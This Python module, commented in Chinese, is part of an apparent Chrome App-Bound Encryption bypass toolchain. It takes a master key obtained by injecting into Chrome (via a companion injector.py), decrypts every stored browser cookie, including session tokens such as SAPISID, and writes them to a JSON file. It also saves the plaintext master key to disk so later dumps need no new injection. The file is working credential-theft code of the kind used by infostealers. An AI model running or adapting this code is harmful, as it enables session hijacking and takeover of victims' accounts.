"""
decrypt_cookies.py — Chrome ABE Cookie 解密模块（分离版）
=========================================================

本模块负责：
  1. 读取 Chrome Local State 中的 app_bound_encrypted_key
  2. 接收来自 injector.py 的明文 AES-256 主密钥和 Cookies SQLite 数据
  3. 解析 SQLite 数据库中的 encrypted_value 字段
  4. 使用 AES-256-GCM 解密每条 Cookie
  5. 将结果序列化为 JSON 文件

使用方式（由 run.py 调用）：
    from decrypt_cookies import read_encrypted_key, decrypt_and_save
    enc_key  = read_encrypted_key(local_state_path)
    results  = decrypt_and_save(master_key, cookies_db_bytes, domain_filter, out_path)

依赖：
    pip install pycryptodome

【Cookie 加密机制演进史】

    Chrome < 80 (2020年前):
        - Cookie 明文存储（历史上的做法，安全性极差）

    Chrome 80-126 (2020-2024):
        - 使用 Windows DPAPI 加密
        - encrypted_value 前缀：b'v10' 或 b'v11'
        - 任何以相同用户身份运行的进程都可解密

    Chrome 127+ (2024年7月起，App-Bound Encryption):
        - 使用 IElevator2 COM 服务加密密钥
        - IElevator2 验证调用者必须是真正的 Chrome 进程
        - encrypted_value 前缀：b'v20'
        - 本模块处理的正是此版本

【AES-256-GCM 算法简介】

    AES-256-GCM（Galois/Counter Mode）是认证加密模式：
    - AES-256：使用 256 位（32字节）密钥的对称加密
    - GCM：提供数据完整性验证（防篡改）
    - 需要：密钥(32B)、Nonce/IV(12B)、密文、认证标签(16B)
    - 每次加密使用唯一的 Nonce，保证相同明文产生不同密文

    Chrome 的选择理由：
    - 硬件加速（AES-NI 指令集）
    - 同时提供加密和完整性保护
    - 每条 Cookie 有独立 Nonce，一条 Cookie 泄露不影响其他
"""

import base64
import json
import os
import re
import sqlite3
import struct
import sys
import tempfile

try:
    from Crypto.Cipher import AES
except ImportError:
    sys.exit("缺少依赖，请运行：pip install pycryptodome")


# ══════════════════════════════════════════════════════════════════════════════
# 函数 1：read_encrypted_key() —— 从 Local State 提取加密主密钥
# ══════════════════════════════════════════════════════════════════════════════

def read_encrypted_key(local_state_path: str) -> bytes:
    """
    读取并解析 Chrome Local State 文件，提取 app_bound_encrypted_key 字段。

    ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
    【Local State 文件的位置与格式】

    路径：%LOCALAPPDATA%\\Google\\Chrome\\User Data\\Local State
    格式：JSON 文件（UTF-8 编码）

    典型结构（简化）：
        {
          "browser": { ... },
          "os_crypt": {
            "app_bound_encrypted_key": "QVBQQ..."  ← 我们需要这个
          },
          "profile": { ... }
        }

    app_bound_encrypted_key 的值是 Base64 编码的二进制数据。

    ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
    【加密密钥的内部结构】

    Base64 解码后的二进制数据结构：

    偏移  内容
    +0    4字节前缀标识符
          通常是 b'APPB' (0x41 50 50 42) — App-Bound Bound 缩写
          某些系统上是 DPAPI 相关的标记（如 0x01 0x00 0x00 0x00）
    +4    加密密钥主体（变长）
          这是 IElevator2 服务的加密输出：
          先被 IElevator2 服务用其私钥加密，
          再被 DPAPI（用户密钥）加密，形成双重保护。

    为什么要跳过前4字节？
        4字节前缀是 Chrome 自定义的格式标记，
        不属于 IElevator2::DecryptData 需要处理的加密数据。
        直接把含前缀的数据传给 DecryptData 会导致解密失败。

    ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
    【使用正则而非 JSON 解析的原因】

    理论上可以用 json.loads() 解析 Local State，但：
    - Local State 文件可能有数百 KB 甚至数 MB（包含大量历史数据）
    - json.loads 会构建完整的 Python 字典，内存开销大
    - 正则表达式只需找到目标字段，更高效
    - Local State 结构固定，正则更不易出错（嵌套层次不复杂）

    参数：
        local_state_path — Local State 文件的完整路径

    返回：
        bytes — 去掉4字节前缀后的加密密钥数据（传给 IElevator2 解密）
    """

    # 读取整个 Local State 文件（JSON 格式）
    with open(local_state_path, "r", encoding="utf-8") as f:
        content = f.read()

    # 用正则表达式提取 app_bound_encrypted_key 的 Base64 值
    # 模式：允许字段名和冒号之间有任意空白，值是双引号内的 Base64 字符
    match = re.search(
        r'"app_bound_encrypted_key"\s*:\s*"([A-Za-z0-9+/=]+)"',
        content
    )
    if not match:
        raise ValueError(
            f"在 {local_state_path} 中未找到 app_bound_encrypted_key\n"
            "请确认 Chrome 版本支持 ABE（127+）且文件未损坏"
        )

    # Base64 解码得到原始二进制数据
    raw_blob = base64.b64decode(match.group(1))
    print(f"[*] 加密密钥原始字节: {len(raw_blob)} 字节，前缀: {raw_blob[:4]!r}")

    # 跳过前4字节前缀（APPB/DPAPI标记），返回纯加密数据
    return raw_blob[4:]


# ══════════════════════════════════════════════════════════════════════════════
# 函数 2：decrypt_cookies() —— AES-256-GCM 解密 Cookie 列表
# ══════════════════════════════════════════════════════════════════════════════

def decrypt_cookies(master_key: bytes, cookies_db_path: str,
                    domain_filter: str = "") -> list:
    """
    从 SQLite Cookies 数据库中读取加密 Cookie，用 AES-256-GCM 解密，
    返回解密后的 Cookie 字典列表。

    ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
    【v20 Cookie 密文格式详解】

    Chrome 127+ 的每条加密 Cookie 存储在 cookies 表的 encrypted_value 字段，
    格式如下（二进制 BLOB）：

    ┌───────────────┬────────────────────┬────────────────────────┬──────────────────┐
    │  版本标记      │   IV / Nonce        │      密文内容           │    GCM 认证标签   │
    │  3 字节        │    12 字节          │    N 字节              │    16 字节        │
    │ b'v20'        │ AES-GCM 随机 Nonce  │ AES-256-GCM 密文       │ 完整性认证标签    │
    └───────────────┴────────────────────┴────────────────────────┴──────────────────┘

    字段说明：
    - 版本标记 (blob[0:3]):
        b'v20' — Chrome 127+ App-Bound Encryption（需要 IElevator2 解密密钥）
        b'v10' — Chrome 80-126 DPAPI 加密（Windows 用户密钥）
        b'v11' — Chrome 80-126 DPAPI（某些变体版本）
        本模块可处理所有三种前缀（密钥来源相同，只要有明文主密钥）

    - IV / Nonce (blob[3:15]):
        12 字节随机数，每条 Cookie 加密时独立生成
        为什么用 12 字节？
          GCM 模式推荐 12 字节 Nonce（96位）
          使用更长的 Nonce 会导致性能下降且增加碰撞概率
          每条 Cookie 用不同 Nonce，即使相同明文也产生不同密文

    - 密文 (blob[15:-16]):
        AES-256-GCM 加密的 Cookie 值的字节表示
        长度 = total_len - 3(前缀) - 12(IV) - 16(Tag)

    - GCM Tag (blob[-16:]):
        16 字节 Galois/Counter Mode 认证标签
        验证数据完整性：任何对密文的篡改都会导致 Tag 验证失败
        这是 AES-GCM 提供的"认证加密"特性

    最小合法长度：3 + 12 + 0 + 16 = 31 字节（无实际内容也至少31字节）

    ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
    【为什么 Chrome 使用 AES-256-GCM？】

    1. 性能：Intel 和 AMD CPU 都支持 AES-NI 硬件加速指令，
       软件实现的 AES-GCM 性能可达数 GB/s

    2. 安全性：
       - AES-256 是目前最强的对称加密之一
       - GCM 模式提供认证加密（AEAD），防止密文被恶意修改
       - 每条 Cookie 有独立 Nonce，实现密钥复用安全性

    3. 标准化：AES-GCM 是 TLS 1.3 的主要加密套件，经过广泛安全审计

    ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
    【SQLite 查询说明】

    Chrome Cookies 数据库（路径：.../User Data/Default/Network/Cookies）
    的 cookies 表主要字段：

    字段名           类型    含义
    host_key         TEXT    Cookie 所属域名（可能有前导 '.'，如 '.google.com'）
    name             TEXT    Cookie 名称（如 "SAPISID"、"__Secure-1PSID"）
    path             TEXT    Cookie 路径（通常是 '/'）
    encrypted_value  BLOB    v20 加密数据（本模块解密的目标）
    expires_utc      INT     过期时间（Chrome 时间格式，见下方说明）
    is_secure        INT     HTTPS-only 标志（1=是）
    is_httponly      INT     HttpOnly 标志（JavaScript 不可访问）
    samesite         INT     SameSite 策略（-1/0=None, 1=Lax, 2=Strict）

    查询使用 LIKE 过滤域名，例如：
        WHERE host_key LIKE '%google%'  → 匹配 .google.com、.googleapis.com 等

    ━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━
    【Chrome 时间戳格式转换】

    Chrome 使用 Windows FILETIME 格式的微秒数存储时间：
    - 基准点：1601年1月1日 00:00:00 UTC
    - 单位：微秒（1秒 = 1,000,000 微秒）

    Unix 时间戳的基准点是 1970年1月1日 00:00:00 UTC。
    两个基准点相差 369 年（从1601到1970），精确值：
        11644473600 秒 = 134774 天 × 86400 秒/天

    转换公式：
        unix_timestamp_seconds = (chrome_timestamp_us - 11644473600 × 1000000) / 1000000

    示例：
        chrome_ts = 13,345,567,890,123,456 微秒
        unix_ts   = (13,345,567,890,123,456 - 11,644,473,600,000,000) / 1,000,000
                  = 1,701,094,290（大约 2023 年 11 月）

    参数：
        master_key       — 32字节 AES-256 明文主密钥
        cookies_db_path  — SQLite Cookies 数据库文件路径
        domain_filter    — 域名过滤关键词（空字符串=不过滤，返回全部）

    返回：
        list of dict — 解密后的 Cookie 字典列表，每项包含：
            name, value, domain, path, expires, secure, httpOnly, sameSite
    """

    # ── 以只读模式打开 SQLite 数据库 ─────────────────────────────────────────
    # URI 格式：file:path?mode=ro 以只读方式连接，防止意外修改
    # check_same_thread=False：允许在主线程外访问（本模块不用多线程，但增加健壮性）
    con = sqlite3.connect(
        f"file:{cookies_db_path}?mode=ro",
        uri=True,
        check_same_thread=False
    )

    # ── 构建 SQL 查询 ─────────────────────────────────────────────────────────
    if domain_filter:
        # 有过滤条件：只查询匹配域名的 Cookie
        sql = (
            "SELECT host_key, name, path, encrypted_value, "
            "       expires_utc, is_secure, is_httponly, samesite "
            "FROM cookies "
            "WHERE host_key LIKE ?"
        )
        params = (f"%{domain_filter}%",)   # LIKE 模糊匹配，% 是通配符
    else:
        # 无过滤：返回所有 Cookie（数量可能很多，Chrome 通常存数千条）
        sql = (
            "SELECT host_key, name, path, encrypted_value, "
            "       expires_utc, is_secure, is_httponly, samesite "
            "FROM cookies"
        )
        params = ()

    rows = con.execute(sql, params).fetchall()
    con.close()
    print(f"[+] 查询到 {len(rows)} 条 Cookie（域名过滤: '{domain_filter}'）")

    # ── Chrome 时间基准偏移量（微秒）─────────────────────────────────────────
    # 1601-01-01 到 1970-01-01 之间的秒数，乘以 1,000,000 转为微秒
    CHROME_EPOCH_OFFSET_US = 11_644_473_600 * 1_000_000

    # SameSite 枚举值到字符串的映射
    # Chrome 源码：net/cookies/cookie_constants.h 中的 CookieSameSite 枚举
    SAMESITE_NAMES = {
        -1: "None",    # UNSPECIFIED（未指定，行为同 None）
         0: "None",    # NO_RESTRICTION
         1: "Lax",     # LAX_MODE
         2: "Strict",  # STRICT_MODE
    }

    results = []

    for row in rows:
        host_key, name, path, encrypted_value, expires_utc, is_secure, is_httponly, samesite = row

        # 将 encrypted_value 转为 bytes（SQLite BLOB 字段可能是 memoryview 或 bytes）
        blob = bytes(encrypted_value)

        # ── 验证 v20/v10/v11 格式 ────────────────────────────────────────────
        # 长度必须 >= 31（最小合法密文：3前缀+12IV+0密文+16Tag）
        if len(blob) < 31:
            continue   # 数据太短，可能是空值或旧版明文存储，跳过

        # 检查版本前缀
        prefix = blob[:3]
        if prefix not in (b'v20', b'v10', b'v11'):
            continue   # 不是 AES-GCM 加密格式，可能是旧版 DPAPI 或明文

        # ── 解析密文结构 ──────────────────────────────────────────────────────
        # blob[0:3]   = 版本前缀（已验证）
        # blob[3:15]  = 12字节 IV（AES-GCM Nonce）
        # blob[15:-16]= 密文（可能是空字符串，表示 Cookie 值为空）
        # blob[-16:]  = 16字节 GCM 认证标签
        iv         = blob[3:15]     # 12 字节 Nonce
        tag        = blob[-16:]     # 16 字节 GCM Tag
        ciphertext = blob[15:-16]   # 实际密文

        # ── AES-256-GCM 解密 ──────────────────────────────────────────────────
        try:
            # 创建 AES-GCM 解密器：
            # - key    = master_key（32字节，AES-256）
            # - mode   = MODE_GCM（认证加密）
            # - nonce  = iv（每条 Cookie 独立的 12 字节随机数）
            cipher = AES.new(master_key, AES.MODE_GCM, nonce=iv)

            # decrypt_and_verify：
            #   1. 用 AES-256-GCM 解密 ciphertext
            #   2. 验证 GCM Tag（如果数据被篡改，抛出 ValueError）
            # 注意：参数顺序是 (ciphertext, tag)，不能搞错
            plaintext_bytes = cipher.decrypt_and_verify(ciphertext, tag)

            # 将解密后的字节转为字符串（Cookie 值通常是 ASCII 或 UTF-8）
            # errors="replace"：遇到无效 UTF-8 字节用 U+FFFD 替换（而非抛出异常）
            cookie_value = plaintext_bytes.decode("utf-8", errors="replace")

        except ValueError:
            # GCM Tag 验证失败：数据可能被截断、损坏，或密钥不正确
            # 静默跳过（不打印，避免刷屏）
            continue
        except Exception:
            # 其他解密异常（内存错误等）
            continue

        # ── 转换 Chrome 时间戳 → Unix 时间戳 ─────────────────────────────────
        if expires_utc and expires_utc > 0:
            # (chrome_us - offset_us) / 1e6 = unix 秒数
            exp_unix = int((expires_utc - CHROME_EPOCH_OFFSET_US) / 1_000_000)
        else:
            exp_unix = -1   # expires_utc = 0 表示会话 Cookie（无固定过期时间）

        # ── 构建 Cookie 字典 ──────────────────────────────────────────────────
        results.append({
            "name":     name,
            "value":    cookie_value,
            "domain":   host_key,
            "path":     path,
            "expires":  exp_unix,
            "secure":   bool(is_secure),           # 0/1 → False/True
            "httpOnly": bool(is_httponly),
            "sameSite": SAMESITE_NAMES.get(samesite, "Lax"),
        })

    print(f"[+] 成功解密 {len(results)} 条 Cookie")
    return results


# ══════════════════════════════════════════════════════════════════════════════
# 函数 3：save_cookies_db() —— 将 SQLite 二进制数据保存到临时文件
# ══════════════════════════════════════════════════════════════════════════════

def save_cookies_db(cookies_data: bytes, output_path: str = "") -> str:
    """
    将从管道接收到的 Cookies SQLite 数据库原始字节保存到磁盘。

    SQLite 是一个完整的单文件数据库格式，我们收到的是整个文件的二进制内容。
    需要先保存到磁盘才能用 sqlite3 模块打开（sqlite3.connect 需要文件路径）。

    也可以用 sqlite3.connect(":memory:") 后 cursor.executescript() 导入，
    但那需要解析 SQL dump 格式。直接保存文件更简单可靠。

    参数：
        cookies_data — 从命名管道读取的 SQLite 文件原始字节
        output_path  — 保存路径（空字符串则自动生成临时路径）

    返回：
        str — 实际保存的文件路径
    """
    if not output_path:
        output_path = os.path.join(tempfile.gettempdir(), "Cookies_py.db")

    with open(output_path, "wb") as f:
        f.write(cookies_data)

    print(f"[+] Cookies DB ({len(cookies_data)} 字节) 已保存到: {output_path}")
    return output_path


# ══════════════════════════════════════════════════════════════════════════════
# 函数 4：save_master_key() —— 保存 AES 主密钥到文件
# ══════════════════════════════════════════════════════════════════════════════

def save_master_key(master_key: bytes, output_path: str = "") -> str:
    """
    将 AES-256 明文主密钥（32字节）保存到二进制文件。

    保存用途：
    - 调试：确认密钥提取成功
    - 重复使用：下次不需要再次注入，可直接用保存的密钥解密新的 Cookies DB
    - 分析：配合其他工具（如 frida-gum）验证密钥正确性

    参数：
        master_key  — 32字节 AES-256 密钥（来自 IElevator2::DecryptData）
        output_path — 输出文件路径（空字符串则自动生成）

    返回：
        str — 实际保存路径
    """
    if not output_path:
        output_path = os.path.join(tempfile.gettempdir(), "abe_master_key_py.bin")

    with open(output_path, "wb") as f:
        f.write(master_key)

    print(f"[+] AES 主密钥 ({len(master_key)} 字节) 已保存到: {output_path}")
    return output_path


# ══════════════════════════════════════════════════════════════════════════════
# 函数 5：decrypt_and_save() —— 完整解密流程（供 run.py 调用）
# ══════════════════════════════════════════════════════════════════════════════

def decrypt_and_save(master_key: bytes, cookies_data: bytes,
                     domain_filter: str = "threatbook",
                     out_json: str = "") -> list:
    """
    整合所有解密步骤：保存数据库 → 解密 Cookie → 输出 JSON。

    完整处理流程：
        1. 将 cookies_data 字节保存为临时 SQLite 文件
        2. 连接 SQLite，查询 encrypted_value 字段
        3. 对每条记录进行 AES-256-GCM 解密
        4. 转换时间戳格式
        5. 将结果写入 JSON 文件
        6. 返回解密结果列表

    参数：
        master_key    — 32字节 AES-256 明文主密钥
        cookies_data  — SQLite Cookies 数据库的原始字节内容
        domain_filter — 域名过滤（如 "google"，空字符串=不过滤）
        out_json      — 输出 JSON 文件路径（空字符串=自动生成）

    返回：
        list of dict — 所有成功解密的 Cookie 字典列表
    """

    if not cookies_data:
        raise ValueError("cookies_data 为空，无法解密")

    if not master_key or len(master_key) != 32:
        raise ValueError(f"主密钥长度错误：期望32字节，实际 {len(master_key)} 字节")

    # 步骤1：保存 Cookies DB
    db_path = save_cookies_db(cookies_data)

    # 步骤2：解密
    results = decrypt_cookies(master_key, db_path, domain_filter)

    # 步骤3：保存 JSON
    if not out_json:
        out_json = os.path.join(tempfile.gettempdir(), "decrypted_cookies.json")

    with open(out_json, "w", encoding="utf-8") as f:
        # ensure_ascii=False：保留中文等 Unicode 字符（Cookie 值可能含中文）
        # indent=2：格式化缩进，方便人眼阅读
        json.dump(results, f, ensure_ascii=False, indent=2)

    print(f"\n[+] 解密完成，共 {len(results)} 条 Cookie → {out_json}")
    return results


# ══════════════════════════════════════════════════════════════════════════════
# 独立运行支持（直接运行 decrypt_cookies.py 进行调试）
# ══════════════════════════════════════════════════════════════════════════════

if __name__ == "__main__":
    """
    独立运行模式：用已有的密钥文件和 Cookies DB 文件进行解密（无需重新注入）。

    用法：
        python decrypt_cookies.py <key_file.bin> <cookies.db> [domain_filter]

    示例：
        python decrypt_cookies.py C:\\Temp\\abe_master_key_py.bin C:\\Temp\\Cookies_py.db
        python decrypt_cookies.py key.bin cookies.db google
    """
    import sys

    if len(sys.argv) < 3:
        print("用法: python decrypt_cookies.py <密钥文件.bin> <Cookies数据库.db> [域名过滤]")
        print("示例: python decrypt_cookies.py key.bin Cookies.db google")
        sys.exit(1)

    key_file    = sys.argv[1]
    db_file     = sys.argv[2]
    domain      = sys.argv[3] if len(sys.argv) > 3 else ""

    # 读取已保存的密钥文件（32字节二进制）
    with open(key_file, "rb") as kf:
        key = kf.read()
    print(f"[*] 读取密钥: {len(key)} 字节，hex: {key.hex()[:32]}...")

    # 读取 Cookies 数据库文件
    with open(db_file, "rb") as df:
        db_bytes = df.read()
    print(f"[*] 读取 Cookies DB: {len(db_bytes)} 字节")

    # 执行解密
    out_path = os.path.join(tempfile.gettempdir(), "standalone_cookies.json")
    cookies  = decrypt_and_save(key, db_bytes, domain, out_path)
    print(f"\n解密完成，结果：{len(cookies)} 条 Cookie")
    if cookies:
        print(f"第一条示例：{json.dumps(cookies[0], ensure_ascii=False)}")
